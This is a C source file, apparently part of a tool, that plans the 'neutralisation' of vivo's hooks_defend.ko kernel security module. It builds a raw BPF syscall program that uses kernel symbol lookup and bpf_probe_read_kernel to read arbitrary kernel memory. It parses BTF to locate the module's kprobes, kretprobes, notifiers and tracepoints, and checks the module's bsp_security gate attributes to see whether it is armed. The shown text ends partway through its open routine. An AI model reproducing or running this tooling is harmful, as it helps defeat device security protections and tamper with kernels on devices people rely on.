// SPDX-License-Identifier: MIT
/* Offset-free vivo hooks_defend.ko neutralisation planner.
 *
 * Discovery uses only the running kernel's BTF and the BPF helpers:
 *   - bpf_kallsyms_lookup_name (helper 0xb3): symbol -> address;
 *   - bpf_probe_read_kernel   (helper 0x71): kernel memory reads.
 * The raw BPF_PROG_TYPE_SYSCALL program and the 96-byte array map follow the
 * contract validated on vivo's 6.6.127 guard builds.
 */
#define _GNU_SOURCE
#include "guard/hooks_defend.h"

#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef __NR_bpf
#define __NR_bpf 280
#endif

#define HD_BTF_PATH "/sys/kernel/btf/vmlinux"
#define HD_BTF_MAX (64u * 1024u * 1024u)
#define HD_BPF_VALUE_SIZE 96
#define HD_KPROBE_TABLE_BUCKETS 64u
#define HD_KPROBE_WALK_MAX 8192
#define HD_NOTIFIER_WALK_MAX 64
#define HD_MODULE_WALK_MAX 1024

/* Map value layout (96 bytes), one BPF_PROG_RUN per operation:
 *   [0..23]  symbol name (NUL-inclusive)
 *   [24..27] name length (0 skips the lookup)
 *   [28..31] mode: 0 none, 1 read raw, 2 read resolved+delta
 *   [32..39] reserved
 *   [40..47] lookup result
 *   [48..55] read result (8 bytes)
 *   [56..63] raw source address
 *   [64..71] delta
 *   [72..79] lookup rc
 *   [80..87] read rc
 */
#define HD_RES_ADDR 40
#define HD_RES_READ 48
#define HD_RAW_ADDR 56
#define HD_DELTA 64
#define HD_LOOKUP_RC 72
#define HD_READ_RC 80

/* BPF instruction encoding (kept as plain bytes to avoid struct bitfield
 * layout assumptions). */
struct hd_bpf_insn {
    uint8_t code;
    uint8_t regs; /* low nibble dst, high nibble src */
    int16_t off;
    int32_t imm;
};

struct hd_attr_map {
    uint32_t map_type, key_size, value_size, max_entries, map_flags;
};

struct hd_attr_elem {
    uint32_t map_fd;
    uint32_t pad;
    uint64_t key;
    uint64_t value;
    uint64_t flags;
};

struct hd_attr_prog {
    uint32_t prog_type, insn_cnt;
    uint64_t insns, license;
    uint32_t log_level, log_size;
    uint64_t log_buf;
    uint32_t kern_version, prog_flags;
};

union hd_bpf_attr {
    struct hd_attr_map map;
    struct hd_attr_elem elem;
    struct hd_attr_prog prog;
    uint8_t raw[128];
};

/* Internal BTF index. */
struct hd_btf {
    unsigned char *buf;
    size_t len;
    const char *strs;
    size_t strs_len;
    uint32_t *offs; /* offs[id - 1] = offset of type id in buf */
    uint32_t ntypes;
};

static void set_err(char *err, size_t errlen, const char *fmt, ...)
{
    va_list ap;

    if (!err || errlen == 0)
        return;
    va_start(ap, fmt);
    vsnprintf(err, errlen, fmt, ap);
    va_end(ap);
    err[errlen - 1] = 0;
}

static void hd_log(struct hd_ctx *ctx, const char *fmt, ...)
{
    char line[384];
    va_list ap;

    if (!ctx || !ctx->log_fn)
        return;
    va_start(ap, fmt);
    vsnprintf(line, sizeof line, fmt, ap);
    va_end(ap);
    line[sizeof line - 1] = 0;
    ctx->log_fn(ctx->log_opaque, line);
}

static uint16_t get_u16(const unsigned char *p)
{
    uint16_t v;

    memcpy(&v, p, sizeof v);
    return v;
}

static uint32_t get_u32(const unsigned char *p)
{
    uint32_t v;

    memcpy(&v, p, sizeof v);
    return v;
}

static int ptr_canonical(uint64_t p)
{
    return (p >> 48) == 0xffffu && p >= 0xffffff0000000000ULL;
}

static int range_contains(const struct hd_targets *t, uint64_t p)
{
    int i;

    for (i = 0; i < t->guard_ranges; i++) {
        uint64_t base = t->range[i].base;
        uint64_t size = t->range[i].size;

        if (size == 0 || !base)
            continue;
        if (p >= base && p - base < size)
            return 1;
    }
    return 0;
}

static void add_range(struct hd_targets *t, uint64_t base, uint64_t size)
{
    if (!base || !size || t->guard_ranges >= (int)(sizeof(t->range) /
                                                    sizeof(t->range[0])))
        return;
    t->range[t->guard_ranges].base = base;
    t->range[t->guard_ranges].size = size;
    t->guard_ranges++;
}

/* ---------------- BTF ---------------- */

static int btf_type_at(const struct hd_btf *b, uint32_t id,
                       const unsigned char **tp, uint32_t *kind,
                       uint32_t *vlen, uint32_t *kflag, uint32_t *size_type)
{
    const unsigned char *p;
    uint32_t info;

    if (!b || !tp || id == 0 || id > b->ntypes)
        return -1;
    p = b->buf + b->offs[id - 1];
    info = get_u32(p + 4);
    *tp = p;
    *kind = (info >> 24) & 0x1fu;
    *vlen = info & 0xffffu;
    if (kflag)
        *kflag = info >> 31;
    if (size_type)
        *size_type = get_u32(p + 8);
    return 0;
}

static const char *btf_str(const struct hd_btf *b, uint32_t off)
{
    const char *p;

    if (!b || !b->strs || off >= b->strs_len)
        return NULL;
    p = b->strs + off;
    if (!memchr(p, 0, b->strs_len - off))
        return NULL;
    return p;
}

/* Resolve TYPEDEF/CONST/VOLATILE/RESTRICT/TYPE_TAG wrappers. */
static int btf_resolve(const struct hd_btf *b, uint32_t *id,
                       const unsigned char **tp, uint32_t *kind,
                       uint32_t *vlen, uint32_t *kflag, uint32_t *size_type)
{
    int depth;

    for (depth = 0; depth < 32; depth++) {
        uint32_t k, st;

        if (btf_type_at(b, *id, tp, &k, vlen, kflag, &st) != 0)
            return -1;
        if (k == 8 || k == 9 || k == 10 || k == 11 || k == 18) {
            *id = st;
            continue;
        }
        if (kind)
            *kind = k;
        if (size_type)
            *size_type = st;
        return 0;
    }
    return -1;
}

static uint32_t btf_find_struct(const struct hd_btf *b, const char *name)
{
    uint32_t id;

    for (id = 1; id <= b->ntypes; id++) {
        const unsigned char *p;
        uint32_t kind, vlen, kflag, name_off;

        if (btf_type_at(b, id, &p, &kind, &vlen, &kflag, NULL) != 0)
            continue;
        if (kind != 4 /* STRUCT */)
            continue;
        name_off = get_u32(p);
        if (strcmp(btf_str(b, name_off) ? btf_str(b, name_off) : "", name) == 0)
            return id;
    }
    return 0;
}

static int btf_field(const struct hd_btf *b, uint32_t type_id,
                     const char *field, uint32_t *byte_off, uint32_t *ftype,
                     uint32_t *bit_size)
{
    const unsigned char *p;
    uint32_t id = type_id, kind, vlen, kflag;
    uint32_t i;

    if (btf_resolve(b, &id, &p, &kind, &vlen, &kflag, NULL) != 0)
        return -1;
    if (kind != 4 && kind != 5)
        return -1;
    for (i = 0; i < vlen; i++) {
        const unsigned char *m = p + 12 + (size_t)i * 12;
        uint32_t name_off = get_u32(m);
        uint32_t mtype = get_u32(m + 4);
        uint32_t moff = get_u32(m + 8);
        const char *nm = btf_str(b, name_off);
        uint32_t bits, bsz = 0;

        if (!nm || strcmp(nm, field) != 0)
            continue;
        if (kflag) {
            bits = moff & 0xffffffu;
            bsz = moff >> 24;
        } else {
            bits = moff;
        }
        if (bits % 8u != 0)
            return -1;
        if (byte_off)
            *byte_off = bits / 8u;
        if (ftype)
            *ftype = mtype;
        if (bit_size)
            *bit_size = bsz;
        return 0;
    }
    return -1;
}

static int btf_array_info(const struct hd_btf *b, uint32_t type_id,
                          uint32_t *elem_type, uint32_t *nelems)
{
    const unsigned char *p;
    uint32_t id = type_id, kind, vlen, kflag;

    if (btf_resolve(b, &id, &p, &kind, &vlen, &kflag, NULL) != 0)
        return -1;
    if (kind != 3 /* ARRAY */)
        return -1;
    if (elem_type)
        *elem_type = get_u32(p + 12);
    if (nelems)
        *nelems = get_u32(p + 20);
    return 0;
}

static int btf_type_size(const struct hd_btf *b, uint32_t type_id,
                         uint32_t *size)
{
    const unsigned char *p;
    uint32_t id = type_id, kind, vlen, kflag, st;

    if (btf_resolve(b, &id, &p, &kind, &vlen, &kflag, &st) != 0)
        return -1;
    if (size)
        *size = st;
    return 0;
}

static int btf_parse(const unsigned char *data, size_t len, struct hd_btf *b,
                     char *err, size_t errlen)
{
    uint32_t hdr_len, type_off, type_len, str_off, str_len, ntypes = 0;
    uint64_t type_base, type_end, str_base, str_end;
    uint64_t p;
    uint32_t cap = 0;

    memset(b, 0, sizeof *b);
    if (len < 24) {
        set_err(err, errlen, "BTF too short (%zu)", len);
        return -1;
    }
    if (get_u16(data) != 0xeb9f) {
        set_err(err, errlen, "bad BTF magic %#x", get_u16(data));
        return -1;
    }
    hdr_len = get_u32(data + 4);
    type_off = get_u32(data + 8);
    type_len = get_u32(data + 12);
    str_off = get_u32(data + 16);
    str_len = get_u32(data + 20);
    if (hdr_len < 24 || (uint64_t)hdr_len + type_off + type_len > len ||
        (uint64_t)hdr_len + str_off + str_len > len) {
        set_err(err, errlen, "BTF header ranges out of bounds");
        return -1;
    }
    type_base = (uint64_t)hdr_len + type_off;
    type_end = type_base + type_len;
    str_base = (uint64_t)hdr_len + str_off;
    str_end = str_base + str_len;
    b->buf = malloc(len);
    if (!b->buf) {
        set_err(err, errlen, "BTF allocation failed");
        return -1;
    }
    memcpy(b->buf, data, len);
    b->len = len;
    b->strs = (const char *)(b->buf + str_base);
    b->strs_len = (size_t)str_len;

    p = type_base;
    while (p < type_end) {
        const unsigned char *tp;
        uint32_t info, kind, vlen, extra = 0;
        uint64_t next;

        if (type_end - p < 12) {
            set_err(err, errlen, "BTF truncated at %#llx", (unsigned long long)p);
            goto fail;
        }
        tp = b->buf + p;
        info = get_u32(tp + 4);
        kind = (info >> 24) & 0x1fu;
        vlen = info & 0xffffu;
        switch (kind) {
        case 1: extra = 4; break;                    /* INT */
        case 2: case 7: case 8: case 9: case 10:
        case 11: case 12: case 16: case 18: extra = 0; break;
        case 3: extra = 12; break;                   /* ARRAY */
        case 4: case 5: extra = vlen * 12u; break;   /* STRUCT/UNION */
        case 6: extra = vlen * 8u; break;            /* ENUM */
        case 13: extra = vlen * 8u; break;           /* FUNC_PROTO */
        case 14: extra = 4; break;                   /* VAR */
        case 15: extra = vlen * 12u; break;          /* DATASEC */
        case 17: extra = 4; break;                   /* DECL_TAG */
        case 19: extra = vlen * 12u; break;          /* ENUM64 */
        default:
            set_err(err, errlen, "BTF unknown kind %u", kind);
            goto fail;
        }
        next = p + 12u + extra;
        if (next > type_end) {
            set_err(err, errlen, "BTF type %u overruns type section", ntypes + 1);
            goto fail;
        }
        if (ntypes == cap) {
            uint32_t ncap = cap ? cap * 2u : 1024u;
            uint32_t *no = realloc(b->offs, (size_t)ncap * sizeof(*no));

            if (!no) {
                set_err(err, errlen, "BTF type index allocation failed");
                goto fail;
            }
            b->offs = no;
            cap = ncap;
        }
        b->offs[ntypes++] = (uint32_t)p;
        p = next;
    }
    b->ntypes = ntypes;
    (void)str_end;
    return 0;

fail:
    free(b->offs);
    free(b->buf);
    memset(b, 0, sizeof *b);
    return -1;
}

static int btf_load_file(struct hd_btf *b, char *err, size_t errlen)
{
    int fd;
    struct stat st;
    unsigned char *buf = NULL;
    size_t cap = 0, used = 0;

    fd = open(HD_BTF_PATH, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        set_err(err, errlen, "open %s: %s", HD_BTF_PATH, strerror(errno));
        return -1;
    }
    if (fstat(fd, &st) == 0 && st.st_size > 0) {
        if ((uint64_t)st.st_size > HD_BTF_MAX) {
            set_err(err, errlen, "BTF too large (%lld)", (long long)st.st_size);
            close(fd);
            return -1;
        }
        cap = (size_t)st.st_size;
    } else {
        cap = 1u << 20;
    }
    buf = malloc(cap);
    if (!buf) {
        set_err(err, errlen, "BTF read allocation failed");
        close(fd);
        return -1;
    }
    for (;;) {
        ssize_t n;

        if (used == cap) {
            size_t ncap;
            unsigned char *nb;

            if (cap >= HD_BTF_MAX) {
                set_err(err, errlen, "BTF exceeds %u bytes", HD_BTF_MAX);
                goto fail;
            }
            ncap = cap * 2u;
            if (ncap > HD_BTF_MAX)
                ncap = HD_BTF_MAX;
            nb = realloc(buf, ncap);
            if (!nb) {
                set_err(err, errlen, "BTF read growth failed");
                goto fail;
            }
            buf = nb;
            cap = ncap;
        }
        n = read(fd, buf + used, cap - used);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            set_err(err, errlen, "read %s: %s", HD_BTF_PATH, strerror(errno));
            goto fail;
        }
        if (n == 0)
            break;
        used += (size_t)n;
    }
    close(fd);
    return btf_parse(buf, used, b, err, errlen) == 0 ? (free(buf), 0) : (free(buf), -1);

fail:
    close(fd);
    free(buf);
    return -1;
}

/* ---------------- BPF read/lookup client ---------------- */

static long bpf_call(int cmd, union hd_bpf_attr *attr, size_t size)
{
    return syscall(__NR_bpf, cmd, attr, size);
}

static void bpf_insn(struct hd_bpf_insn *p, uint8_t code, int dst, int src,
                     int16_t off, int32_t imm)
{
    p->code = code;
    p->regs = (uint8_t)(((src & 0xf) << 4) | (dst & 0xf));
    p->off = off;
    p->imm = imm;
}

static int bpf_setup(struct hd_ctx *ctx, char *err, size_t errlen)
{
    static const char license[] = "GPL";
    union hd_bpf_attr a;
    struct hd_bpf_insn i[34];
    char *log = NULL;
    int mfd, pfd;

    memset(&a, 0, sizeof a);
    a.map.map_type = 2; /* BPF_MAP_TYPE_ARRAY */
    a.map.key_size = 4;
    a.map.value_size = HD_BPF_VALUE_SIZE;
    a.map.max_entries = 1;
    mfd = (int)bpf_call(0 /* BPF_MAP_CREATE */, &a, sizeof(a.map));
    if (mfd < 0) {
        set_err(err, errlen, "BPF_MAP_CREATE: %s", strerror(errno));
        return -1;
    }

    memset(i, 0, sizeof i);
    /* r1 = map_value (BPF_PSEUDO_MAP_VALUE, src_reg 2) */
    bpf_insn(&i[0], 0x18, 1, 2, 0, mfd);
    bpf_insn(&i[1], 0x00, 0, 0, 0, 0);
    /* r9 = map_value */
    bpf_insn(&i[2], 0xbf, 9, 1, 0, 0);
    /* name_len = *(u32 *)(map + 24); r2 = name_len & 31 */
    bpf_insn(&i[3], 0x61, 2, 1, 24, 0);
    bpf_insn(&i[4], 0x57, 2, 0, 0, 31);
    /* if name_len == 0 goto skip_lookup (i[12]) */
    bpf_insn(&i[5], 0x15, 2, 0, 6, 0);
    /* bpf_kallsyms_lookup_name(map, name_len, 0, map+40) */
    bpf_insn(&i[6], 0xb7, 3, 0, 0, 0);
    bpf_insn(&i[7], 0xbf, 4, 1, 0, 0);
    bpf_insn(&i[8], 0x07, 4, 0, 0, 40);
    bpf_insn(&i[9], 0x85, 0, 0, 0, 0xb3);
    bpf_insn(&i[10], 0xbf, 6, 0, 0, 0); /* r6 = lookup rc */
    bpf_insn(&i[11], 0x05, 0, 0, 2, 0); /* goto store_lookup_rc (i[14]) */
    bpf_insn(&i[12], 0xb7, 6, 0, 0, -1);
    bpf_insn(&i[13], 0xb7, 0, 0, 0, 0);
    bpf_insn(&i[14], 0x7b, 9, 6, HD_LOOKUP_RC, 0);
    /* mode = *(u32 *)(map + 28) & 3 */
    bpf_insn(&i[15], 0x61, 7, 9, 28, 0);
    bpf_insn(&i[16], 0x57, 7, 0, 0, 3);
    bpf_insn(&i[17], 0x15, 7, 0, 14, 0); /* mode 0 -> exit (i[32]) */
    bpf_insn(&i[18], 0x15, 7, 0, 4, 1);  /* mode 1 -> raw address (i[23]) */
    /* mode 2: resolved + delta */
    bpf_insn(&i[19], 0x79, 3, 9, HD_RES_ADDR, 0);
    bpf_insn(&i[20], 0x79, 8, 9, HD_DELTA, 0);
    bpf_insn(&i[21], 0x0f, 3, 8, 0, 0);
    bpf_insn(&i[22], 0x05, 0, 0, 1, 0);  /* goto read (i[24]) */
    bpf_insn(&i[23], 0x79, 3, 9, HD_RAW_ADDR, 0);
    /* bpf_probe_read_kernel(map+48, 8, r3) */
    bpf_insn(&i[24], 0xbf, 1, 9, 0, 0);
    bpf_insn(&i[25], 0x07, 1, 0, 0, HD_RES_READ);
    bpf_insn(&i[26], 0xb7, 2, 0, 0, 8);
    bpf_insn(&i[27], 0x85, 0, 0, 0, 0x71);
    bpf_insn(&i[28], 0xbf, 7, 0, 0, 0);
    bpf_insn(&i[29], 0x7b, 9, 7, HD_READ_RC, 0);
    bpf_insn(&i[30], 0xb7, 0, 0, 0, 0);
    bpf_insn(&i[31], 0x95, 0, 0, 0, 0);
    bpf_insn(&i[32], 0xb7, 0, 0, 0, 0);
    bpf_insn(&i[33], 0x95, 0, 0, 0, 0);

    log = calloc(1, 16 * 1024);
    if (!log) {
        close(mfd);
        set_err(err, errlen, "BPF log allocation failed");
        return -1;
    }
    memset(&a, 0, sizeof a);
    a.prog.prog_type = 31;      /* BPF_PROG_TYPE_SYSCALL */
    a.prog.insn_cnt = 34;
    a.prog.insns = (uint64_t)(uintptr_t)i;
    a.prog.license = (uint64_t)(uintptr_t)license;
    a.prog.log_level = 1;
    a.prog.log_size = 16 * 1024;
    a.prog.log_buf = (uint64_t)(uintptr_t)log;
    a.prog.prog_flags = 16;     /* BPF_F_SLEEPABLE (required) */
    pfd = (int)bpf_call(5 /* BPF_PROG_LOAD */, &a, sizeof(a.prog));
    if (pfd < 0) {
        size_t ll = strlen(log);
        const char *tail = ll > 400 ? log + ll - 400 : log;

        set_err(err, errlen, "BPF_PROG_LOAD: %s; log-tail: %s",
                strerror(errno), tail);
        free(log);
        close(mfd);
        return -1;
    }
    free(log);
    ctx->map_fd = mfd;
    ctx->prog_fd = pfd;
    return 0;
}

static int bpf_run(struct hd_ctx *ctx, const char *name, uint32_t mode,
                   uint64_t raw, uint64_t delta, int64_t *lookup_rc,
                   uint64_t *read_val, int64_t *read_rc)
{
    union hd_bpf_attr a;
    unsigned char v[HD_BPF_VALUE_SIZE];
    uint32_t key = 0;
    size_t n = 0;
    int64_t lrc = -9, rrc = -9;
    uint64_t rr = 0;

    memset(v, 0, sizeof v);
    if (name) {
        n = strlen(name) + 1;
        if (n > 24)
            return -3;
        memcpy(v, name, n);
        memcpy(v + 24, &(uint32_t){(uint32_t)n}, 4);
    }
    memcpy(v + 28, &mode, 4);
    memcpy(v + HD_RAW_ADDR, &raw, 8);
    memcpy(v + HD_DELTA, &delta, 8);

    memset(&a, 0, sizeof a);
    a.elem.map_fd = (uint32_t)ctx->map_fd;
    a.elem.key = (uint64_t)(uintptr_t)&key;
    a.elem.value = (uint64_t)(uintptr_t)v;
    if (bpf_call(2 /* BPF_MAP_UPDATE_ELEM */, &a, sizeof(a.elem)) < 0)
        return -3;

    memset(&a, 0, sizeof a);
    memcpy(a.raw, &(uint32_t){(uint32_t)ctx->prog_fd}, 4);
    if (bpf_call(10 /* BPF_PROG_TEST_RUN */, &a, 0x50) < 0)
        return -3;

    memset(&a, 0, sizeof a);
    a.elem.map_fd = (uint32_t)ctx->map_fd;
    a.elem.key = (uint64_t)(uintptr_t)&key;
    a.elem.value = (uint64_t)(uintptr_t)v;
    if (bpf_call(1 /* BPF_MAP_LOOKUP_ELEM */, &a, sizeof(a.elem)) < 0)
        return -3;

    memcpy(&lrc, v + HD_LOOKUP_RC, 8);
    memcpy(&rrc, v + HD_READ_RC, 8);
    memcpy(&rr, v + HD_RES_READ, 8);
    if (lookup_rc)
        *lookup_rc = lrc;
    if (read_val)
        *read_val = rr;
    if (read_rc)
        *read_rc = rrc;
    return 0;
}

/* The lookup result needs its own field; re-run and fetch it.  Kept separate
 * from bpf_run's read-result output so callers cannot confuse the two. */
static int bpf_lookup_addr(struct hd_ctx *ctx, const char *name, uint64_t *addr,
                           int64_t *lrc_out)
{
    union hd_bpf_attr a;
    unsigned char v[HD_BPF_VALUE_SIZE];
    uint32_t key = 0;
    size_t n;
    int64_t lrc = -9;
    uint64_t addr_out = 0;

    if (!ctx || !name || !addr)
        return -EINVAL;
    n = strlen(name) + 1;
    if (n > 24)
        return -EINVAL;
    memset(v, 0, sizeof v);
    memcpy(v, name, n);
    memcpy(v + 24, &(uint32_t){(uint32_t)n}, 4);

    memset(&a, 0, sizeof a);
    a.elem.map_fd = (uint32_t)ctx->map_fd;
    a.elem.key = (uint64_t)(uintptr_t)&key;
    a.elem.value = (uint64_t)(uintptr_t)v;
    if (bpf_call(2, &a, sizeof(a.elem)) < 0)
        return -EIO;
    memset(&a, 0, sizeof a);
    memcpy(a.raw, &(uint32_t){(uint32_t)ctx->prog_fd}, 4);
    if (bpf_call(10, &a, 0x50) < 0)
        return -EIO;
    memset(&a, 0, sizeof a);
    a.elem.map_fd = (uint32_t)ctx->map_fd;
    a.elem.key = (uint64_t)(uintptr_t)&key;
    a.elem.value = (uint64_t)(uintptr_t)v;
    if (bpf_call(1, &a, sizeof(a.elem)) < 0)
        return -EIO;
    memcpy(&lrc, v + HD_LOOKUP_RC, 8);
    memcpy(&addr_out, v + HD_RES_ADDR, 8);
    if (lrc_out)
        *lrc_out = lrc;
    if (lrc == 0 && addr_out)
        *addr = addr_out;
    return lrc == 0 ? 0 : (int)lrc;
}

int hd_read64(struct hd_ctx *ctx, uint64_t addr, uint64_t *val)
{
    int64_t rrc = -9;
    uint64_t rr = 0;
    int tr;

    if (!ctx || !val)
        return -1;
    tr = bpf_run(ctx, NULL, 1, addr, 0, NULL, &rr, &rrc);
    if (tr != 0 || rrc != 0)
        return -1;
    *val = rr;
    return 0;
}

static int hd_read32(struct hd_ctx *ctx, uint64_t addr, uint32_t *val)
{
    uint64_t w = 0;

    if (hd_read64(ctx, addr & ~7ULL, &w) != 0)
        return -1;
    *val = (uint32_t)(w >> ((addr & 7u) * 8u));
    return 0;
}

static int hd_read_cstr(struct hd_ctx *ctx, uint64_t ptr, char *out,
                        size_t maxlen)
{
    uint64_t aligned = ptr & ~7ULL;
    unsigned shift = (unsigned)(ptr & 7u);
    size_t used = 0;
    int i;

    if (!out || maxlen == 0)
        return -1;
    out[0] = 0;
    if (!ptr || !ptr_canonical(ptr))
        return -1;
    for (i = 0; i < 8 && used + 1 < maxlen; i++) {
        uint64_t w = 0;
        unsigned char b[8];
        unsigned j;

        if (hd_read64(ctx, aligned, &w) != 0)
            break;
        memcpy(b, &w, 8);
        for (j = shift; j < 8 && used + 1 < maxlen; j++) {
            out[used++] = (char)b[j];
            if (b[j] == 0)
                return (int)(used - 1);
        }
        aligned += 8;
        shift = 0;
    }
    out[used] = 0;
    return (int)used;
}

/* ---------------- BTF layout resolution ---------------- */

static int req_field(const struct hd_btf *b, uint32_t stype, const char *sname,
                     const char *field, uint32_t *off, uint32_t *ftype)
{
    if (!stype)
        return -1;
    if (btf_field(b, stype, field, off, ftype, NULL) != 0)
        return -1;
    (void)sname;
    return 0;
}

static int hd_layout(struct hd_ctx *ctx, char *err, size_t errlen)
{
    struct hd_btf *b = (struct hd_btf *)ctx->btf;
    struct hd_targets *L = &ctx->layout_cache;
    uint32_t module, module_memory, module_layout, hlist, kprobe, kretprobe;
    uint32_t notifier, bnh, tp;
    uint32_t ft = 0, elem = 0, n = 0, stride = 0;

    memset(L, 0, sizeof *L);
    module = btf_find_struct(b, "module");
    module_memory = btf_find_struct(b, "module_memory");
    module_layout = btf_find_struct(b, "module_layout");
    hlist = btf_find_struct(b, "hlist_node");
    kprobe = btf_find_struct(b, "kprobe");
    kretprobe = btf_find_struct(b, "kretprobe");
    notifier = btf_find_struct(b, "notifier_block");
    bnh = btf_find_struct(b, "blocking_notifier_head");
    tp = btf_find_struct(b, "tracepoint");
    if (!module || !hlist || !kprobe || !kretprobe || !notifier || !bnh ||
        !tp) {
        set_err(err, errlen, "BTF missing structs: module=%u mem=%u hlist=%u "
                "kprobe=%u kretprobe=%u notifier=%u bnh=%u tracepoint=%u",
                module, module_memory, hlist, kprobe, kretprobe, notifier, bnh,
                tp);
        return -1;
    }
    if (req_field(b, module, "module", "list", &L->off_module_list, &ft) ||
        req_field(b, module, "module", "name", &L->off_module_name, NULL)) {
        set_err(err, errlen, "BTF module identity fields unresolved");
        return -1;
    }
    if (req_field(b, module, "module", "mem", &L->off_module_mem, &ft) == 0 &&
        module_memory) {
        if (btf_array_info(b, ft, &elem, &n) || !n || n > 16) {
            set_err(err, errlen, "BTF module.mem fields unresolved");
            return -1;
        }
        L->module_mem_elems = n;
        if (btf_type_size(b, elem, &stride) || !stride) {
            set_err(err, errlen, "BTF module_memory size unresolved");
            return -1;
        }
        L->module_mem_stride = stride;
        if (req_field(b, module_memory, "module_memory", "base",
                      &L->off_module_memory_base, NULL) ||
            req_field(b, module_memory, "module_memory", "size",
                      &L->off_module_memory_size, NULL)) {
            set_err(err, errlen, "BTF module_memory fields unresolved");
            return -1;
        }
    } else {
        /* Linux <= 6.1: struct module has core_layout/init_layout instead of
         * mem[]; module_layout.base/size are the guard-owned windows. */
        L->module_layout_legacy = 1;
        if (!module_layout ||
            req_field(b, module_layout, "module_layout", "base",
                      &L->off_module_layout_base, NULL) ||
            req_field(b, module_layout, "module_layout", "size",
                      &L->off_module_layout_size, NULL) ||
            req_field(b, module, "module", "core_layout",
                      &L->off_module_core_layout, NULL)) {
            set_err(err, errlen, "BTF module layout fields unresolved");
            return -1;
        }
        if (req_field(b, module, "module", "init_layout",
                      &L->off_module_init_layout, NULL) != 0)
            L->off_module_init_layout = 0;
    }
    if (req_field(b, hlist, "hlist_node", "next", &L->off_hlist_next, NULL) ||
        req_field(b, btf_find_struct(b, "list_head"), "list_head", "next",
                  &L->off_list_next, NULL)) {
        set_err(err, errlen, "BTF list node fields unresolved");
        return -1;
    }
    if (req_field(b, kprobe, "kprobe", "hlist", &L->off_kprobe_hlist, NULL) ||
        req_field(b, kprobe, "kprobe", "list", &L->off_kprobe_list, NULL) ||
        req_field(b, kprobe, "kprobe", "addr", &L->off_kprobe_addr, NULL) ||
        req_field(b, kprobe, "kprobe", "symbol_name",
                  &L->off_kprobe_symbol_name, NULL) ||
        req_field(b, kprobe, "kprobe", "pre_handler",
                  &L->off_kprobe_pre, NULL) ||
        req_field(b, kprobe, "kprobe", "post_handler",
                  &L->off_kprobe_post, NULL)) {
        set_err(err, errlen, "BTF kprobe fields unresolved");
        return -1;
    }
    if (req_field(b, kretprobe, "kretprobe", "kp", &L->off_kretprobe_kp, NULL) ||
        req_field(b, kretprobe, "kretprobe", "handler",
                  &L->off_kretprobe_handler, NULL) ||
        req_field(b, kretprobe, "kretprobe", "entry_handler",
                  &L->off_kretprobe_entry, NULL)) {
        set_err(err, errlen, "BTF kretprobe fields unresolved");
        return -1;
    }
    if (req_field(b, notifier, "notifier_block", "notifier_call",
                  &L->off_notifier_call, NULL) ||
        req_field(b, notifier, "notifier_block", "next",
                  &L->off_notifier_next, NULL) ||
        req_field(b, bnh, "blocking_notifier_head", "head",
                  &L->off_blocking_head, NULL)) {
        set_err(err, errlen, "BTF notifier fields unresolved");
        return -1;
    }
    if (req_field(b, tp, "tracepoint", "funcs", &L->off_tracepoint_funcs,
                  NULL)) {
        set_err(err, errlen, "BTF tracepoint.funcs unresolved");
        return -1;
    }
    L->btf_ok = 1;
    return 0;
}

/* ---------- auto-enable probe ---------- */

static int proc_has_module(const char *module_name, int *readable)
{
    FILE *f;
    char line[512];
    size_t n = strlen(module_name);
    int found = 0;

    *readable = 0;
    f = fopen("/proc/modules", "r");
    if (!f)
        return 0;
    *readable = 1;
    while (fgets(line, sizeof line, f)) {
        if (strncmp(line, module_name, n) == 0 &&
            (line[n] == ' ' || line[n] == '\t' || line[n] == '\n' ||
             line[n] == '\0')) {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found;
}

static int read_bsp_word(const char *name, int *val)
{
    char path[256], buf[64];
    int fd;
    ssize_t r;
    char *end = NULL;
    long v;

    snprintf(path, sizeof path, "/sys/kernel/bsp_security/%s", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    r = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (r <= 0)
        return -1;
    buf[r] = 0;
    while (r > 0 && (buf[r - 1] == '\n' || buf[r - 1] == '\r' ||
                     buf[r - 1] == ' ' || buf[r - 1] == '\t'))
        buf[--r] = 0;
    errno = 0;
    v = strtol(buf, &end, 0);
    if (errno || end == buf || *end)
        return -1;
    *val = (int)v;
    return 0;
}

int hd_auto_enable(const char *module_name, char *reason, size_t reason_len)
{
    static const char *const attrs[] = {
        "insko_dfd_on", "kptr_dfd_on", "dbgfs_dfd_on", "def_on",
    };
    char modpath[256];
    char armed[128] = "";
    int readable = 0, present, i, readable_attrs = 0, any_armed = 0;

    if (!module_name || !module_name[0]) {
        set_err(reason, reason_len, "no module name");
        return 0;
    }
    present = proc_has_module(module_name, &readable);
    snprintf(modpath, sizeof modpath, "/sys/module/%s", module_name);
    if (!present && access(modpath, F_OK) == 0)
        present = 1;
    if (!present) {
        if (readable)
            set_err(reason, reason_len,
                    "absent (no %s in /proc/modules or sysfs)", module_name);
        else
            set_err(reason, reason_len,
                    "absent (no /sys/module/%s; /proc/modules unreadable)",
                    module_name);
        return 0;
    }
    for (i = 0; i < (int)(sizeof attrs / sizeof attrs[0]); i++) {
        int v = 0;

        if (read_bsp_word(attrs[i], &v) == 0) {
            readable_attrs++;
            if (v != 0) {
                size_t used = strlen(armed);
                snprintf(armed + used, sizeof armed - used, "%s%s=%d",
                         used ? "," : "", attrs[i], v);
                any_armed = 1;
            }
        }
    }
    if (!readable_attrs) {
        set_err(reason, reason_len,
                "present; bsp_security attributes unreadable (enabling)");
        return 1;
    }
    if (any_armed) {
        set_err(reason, reason_len, "present; armed (%s)", armed);
        return 1;
    }
    set_err(reason, reason_len, "present; unarmed (all %d gate words 0)",
            readable_attrs);
    return 0;
}

int hd_open(struct hd_ctx *ctx, char *err, size_t errlen)
{
    struct hd_btf *b;

    if (!ctx) {
        set_err(err, errlen, "null context");
        return -1;
    }
    memset(ctx, 0, sizeof *ctx);
    ctx->map_fd = -1;
    ctx->prog_fd = -1;
    b = calloc(1, sizeof *b);
    if (!b) {
        set_err(err, errlen, "BTF context allocation failed");
        return -1;
    }
    ctx->btf = b;
    if (btf_load_file(b, err, errlen) != 0)
        goto fail;
    if (hd_layout(ctx, err, errlen) != 0)
        goto fail;
    if (bpf_setup(ctx, err, errlen) != 0)
        goto fail;
